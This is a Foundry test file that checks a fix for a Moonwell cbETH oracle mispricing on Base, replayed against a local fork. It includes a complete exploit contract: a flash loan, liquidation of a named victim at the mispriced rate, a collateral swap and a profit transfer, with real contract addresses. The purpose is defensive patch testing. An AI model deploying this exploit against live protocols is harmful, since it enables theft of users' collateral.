// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.23;

import "forge-std/Test.sol";

// Patch verification for the Moonwell cbETH oracle incident (Base, Feb 2026).
//
// MIP-X43 pointed Moonwell's cbETH price at an OEV wrapper over the Chainlink
// "CBETH / ETH" exchange-rate feed. ChainlinkOracle treats every feed as a USD price,
// so cbETH was priced at ~$1.12 (the cbETH/ETH rate) instead of ~$2,200.
//
// The fix (patch/fix.diff): ChainlinkOracle.getPrice() checks the feed's description;
// a feed quoted in ETH ("... / ETH") is multiplied by the ETH/USD price (the WETH
// market's feed), i.e. cbETH/ETH x ETH/USD, the composition MIP-B57 restored.
// The patched runtime in patch/runtime/<address>.hex is built by crypto-training's
// scripts/build-poc-patch.mjs (same bytes the EVM Playground runs in "Patched" mode).
//
// Run offline: _shared/run_poc.sh 2026-02-Moonwell_exp --match-path test/Moonwell_patch.sol -vv

interface IMwToken {
    function liquidateBorrow(address borrower, uint256 repayAmount, address mTokenCollateral) external returns (uint256);
    function borrowBalanceCurrent(address) external returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function redeem(uint256) external returns (uint256);
}

interface IMwComptroller {
    function getAccountLiquidity(address) external view returns (uint256, uint256, uint256);
}

interface IMwOracle {
    function getUnderlyingPrice(address mToken) external view returns (uint256);
}

interface IFeed {
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80);
    function decimals() external view returns (uint8);
    function description() external view returns (string memory);
}

interface IWethLike {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function withdraw(uint256) external;
}

interface IClPool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external;
}

address constant MWETH = 0x628ff693426583D9a7FB391E54366292F509D457;
address constant MCBETH = 0x3bf93770f2d4a794c3d9EBEfBAeBAE2a8f09A5E5;
address constant MUSDC = 0xEdc817A28E8B93B03976FBd4a3dDBc9f7D176c22;
address constant MWSTETH = 0x627Fe393Bc6EdDA28e99AE648fD6fF362514304b;
address constant MRETH = 0xCB1DaCd30638ae38F2B94eA64F066045B7D45f44;
address constant CBETH = 0x2Ae3F1Ec7F1F5012CFEab0185bfc7aa3cf0DEc22;
address constant WETH = 0x4200000000000000000000000000000000000006;
address constant FLASH_POOL = 0x861A2922bE165a5Bd41b1E482B49216b465e1B5F;
address constant SWAP_POOL = 0x47cA96Ea59C13F72745928887f84C9F52C3D7348;
address constant COMPTROLLER = 0xfBb21d0380beE3312B33c4353c8936a0F13EF26C;
address constant ORACLE = 0xEC942bE8A8114bFD0396A5052c36027f2cA6a9d0; // ChainlinkOracle (patched)
address constant CBETH_FEED = 0x67996D1ff7a3711a91E2839d1059Fcb950C0495D; // OEV wrapper over Chainlink CBETH / ETH
address constant WETH_FEED = 0xeb083d234ec636A10325ea42bCbbE09Aa56d1547; // OEV wrapper over Chainlink ETH / USD
address constant CBETH_ETH_AGGREGATOR = 0x08F9654349B33B955133b28e35dbEcCe9950c219;
address constant VICTIM = 0x4C1A699166CD60473040d0618C47Ad82251B9D0f;

/// The attack contract the EVM Playground replays (test/2026-02-Moonwell.sol, itself
/// test/Moonwell_exp.sol's AttackContract with the exact-wei requires softened: the
/// offline state yields a cbETH swap amount 1 wei off the live-RPC trace). Same calls,
/// same amounts; it can run against both oracle versions.
contract MoonwellAttacker {
    address owner;
    address victim = VICTIM;

    constructor() {
        owner = msg.sender;
    }

    function start() public {
        require(IMwToken(MWETH).borrowBalanceCurrent(victim) > 0, "no debt");
        IClPool(FLASH_POOL).flash(address(this), 129_906_284_941_311_087, 0, abi.encode(129_906_284_941_311_087));
    }

    function uniswapV3FlashCallback(uint256 amount0Delta, uint256, bytes calldata data) external {
        uint256 amount = abi.decode(data, (uint256));
        IWethLike(WETH).approve(MWETH, amount);

        IMwToken(MWETH).liquidateBorrow(victim, amount, MCBETH);

        IMwToken(MCBETH).redeem(IMwToken(MCBETH).balanceOf(address(this)));
        IClPool(SWAP_POOL).swap(address(this), true, int256(IWethLike(CBETH).balanceOf(address(this))), 4_295_128_740, "");

        IWethLike(WETH).transfer(FLASH_POOL, amount + amount0Delta);
        IWethLike(WETH).withdraw(IWethLike(WETH).balanceOf(address(this)));

        (bool success,) = owner.call{value: address(this).balance}("");
        require(success, "failed");
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256, bytes calldata) external {
        require(amount0Delta > 0, "no amount in");
        IWethLike(CBETH).transfer(msg.sender, uint256(amount0Delta));
    }

    receive() external payable {}
}

contract MoonwellPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xec942be8a8114bfd0396a5052c36027f2ca6a9d0.hex";
    // Chainlink aggregator storage slot 0x30 = s_description "CBETH / ETH" (short string),
    // read from Base at block 42,194,663 (cast storage ... 48 --block 42194663). The sparse
    // anvil_state.json never captured it because the vulnerable code never reads it.
    bytes32 constant CBETH_ETH_DESCRIPTION = 0x4342455448202f20455448000000000000000000000000000000000000000016;

    MoonwellAttacker attack;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 42_194_663);
        // The attack tx ran 2 s after the dumped block's timestamp; the attack's exact
        // borrowBalanceCurrent(victim) check accrues interest to block.timestamp (the
        // Playground config uses the same setup.blockTimestamp).
        vm.warp(1_771_178_675);
        vm.store(CBETH_ETH_AGGREGATOR, bytes32(uint256(0x30)), CBETH_ETH_DESCRIPTION);
        // anvil_state.json already holds the original attack contract at this test's
        // CREATE address (CreateCollision), so deploy the same code with CREATE2.
        attack = new MoonwellAttacker{salt: bytes32(uint256(0x6d6f6f6e))}();
    }

    function _applyPatch() internal {
        vm.etch(ORACLE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _answer(address feed) internal view returns (uint256) {
        (, int256 a,,,) = IFeed(feed).latestRoundData();
        return uint256(a) * 10 ** (18 - IFeed(feed).decimals());
    }

    /// Control: on the original oracle the same attack seizes the victim's cbETH for ~0.13 WETH.
    function test_vulnerable_liquidationSeizesCollateral() public {
        uint256 collateralBefore = IMwToken(MCBETH).balanceOf(VICTIM);
        uint256 cbEthPrice = IMwOracle(ORACLE).getUnderlyingPrice(MCBETH);
        uint256 ethBefore = address(this).balance;
        attack.start();
        uint256 profit = address(this).balance - ethBefore;
        uint256 collateralAfter = IMwToken(MCBETH).balanceOf(VICTIM);
        emit log_named_decimal_uint("vulnerable: cbETH price (USD)", cbEthPrice, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", profit, 18);
        emit log_named_uint("vulnerable: victim mcbETH before", collateralBefore);
        emit log_named_uint("vulnerable: victim mcbETH after", collateralAfter);
        assertLt(cbEthPrice, 2e18, "cbETH priced at the raw cbETH/ETH rate");
        assertGt(profit, 272 ether, "attacker nets ~272 ETH");
        assertLt(collateralAfter, collateralBefore / 1000, "victim's collateral is drained");
    }

    /// The patched oracle: the same attack reverts and the victim keeps its collateral and debt.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 collateralBefore = IMwToken(MCBETH).balanceOf(VICTIM);
        uint256 debtBefore = IMwToken(MWETH).borrowBalanceCurrent(VICTIM);
        uint256 ethBefore = address(this).balance;

        // liquidateBorrow() is refused (returns an error code, seizes nothing), so the
        // attacker redeems 0 mcbETH and the Aerodrome pool rejects the 0-amount swap.
        vm.expectRevert(bytes("AS"));
        attack.start();

        assertEq(address(this).balance, ethBefore, "attacker gets nothing");
        assertEq(IMwToken(MCBETH).balanceOf(VICTIM), collateralBefore, "victim keeps its mcbETH");
        assertEq(IMwToken(MWETH).borrowBalanceStored(VICTIM), debtBefore, "victim's debt untouched");

        // The refusal itself: a liquidator repaying the same 0.1299 WETH directly gets a
        // non-zero error code back and seizes nothing.
        address liquidator = makeAddr("liquidator");
        deal(WETH, liquidator, 129_906_284_941_311_087);
        vm.startPrank(liquidator);
        IWethLike(WETH).approve(MWETH, type(uint256).max);
        uint256 err = IMwToken(MWETH).liquidateBorrow(VICTIM, 129_906_284_941_311_087, MCBETH);
        vm.stopPrank();
        emit log_named_uint("patched: direct liquidateBorrow error code", err);
        assertGt(err, 0, "liquidation refused");
        assertEq(IMwToken(MCBETH).balanceOf(liquidator), 0, "nothing seized");
        assertEq(IMwToken(MCBETH).balanceOf(VICTIM), collateralBefore, "victim still keeps its mcbETH");
    }

    /// The patched oracle prices cbETH as cbETH/ETH x ETH/USD, leaves USD-quoted and
    /// composite feeds untouched, and reports the victim's account as healthy.
    function test_patched_cbEthPricedInUsd() public {
        uint256 wethBefore = IMwOracle(ORACLE).getUnderlyingPrice(MWETH);
        uint256 usdcBefore = IMwOracle(ORACLE).getUnderlyingPrice(MUSDC);
        uint256 wstEthBefore = IMwOracle(ORACLE).getUnderlyingPrice(MWSTETH);
        uint256 rEthBefore = IMwOracle(ORACLE).getUnderlyingPrice(MRETH);
        (, uint256 liquidityBefore, uint256 shortfallBefore) = IMwComptroller(COMPTROLLER).getAccountLiquidity(VICTIM);

        _applyPatch();

        assertEq(IFeed(CBETH_FEED).description(), "CBETH / ETH");
        uint256 expected = _answer(CBETH_FEED) * _answer(WETH_FEED) / 1e18;
        uint256 cbEthPrice = IMwOracle(ORACLE).getUnderlyingPrice(MCBETH);
        emit log_named_decimal_uint("patched: cbETH price (USD)", cbEthPrice, 18);
        emit log_named_decimal_uint("patched: WETH price (USD)", IMwOracle(ORACLE).getUnderlyingPrice(MWETH), 18);
        assertEq(cbEthPrice, expected, "cbETH = cbETH/ETH x ETH/USD");
        assertGt(cbEthPrice, IMwOracle(ORACLE).getUnderlyingPrice(MWETH), "cbETH trades above ETH");

        assertEq(IMwOracle(ORACLE).getUnderlyingPrice(MWETH), wethBefore, "WETH price unchanged");
        assertEq(IMwOracle(ORACLE).getUnderlyingPrice(MUSDC), usdcBefore, "USDC price unchanged");
        assertEq(IMwOracle(ORACLE).getUnderlyingPrice(MWSTETH), wstEthBefore, "wstETH composite unchanged");
        assertEq(IMwOracle(ORACLE).getUnderlyingPrice(MRETH), rEthBefore, "rETH composite unchanged");

        (, uint256 liquidity, uint256 shortfall) = IMwComptroller(COMPTROLLER).getAccountLiquidity(VICTIM);
        emit log_named_decimal_uint("vulnerable: victim shortfall (USD)", shortfallBefore, 18);
        emit log_named_decimal_uint("vulnerable: victim liquidity (USD)", liquidityBefore, 18);
        emit log_named_decimal_uint("patched: victim shortfall (USD)", shortfall, 18);
        emit log_named_decimal_uint("patched: victim liquidity (USD)", liquidity, 18);
        assertGt(shortfallBefore, 0, "vulnerable: victim looks underwater");
        assertEq(shortfall, 0, "patched: victim is not underwater");
    }

    receive() external payable {}
}
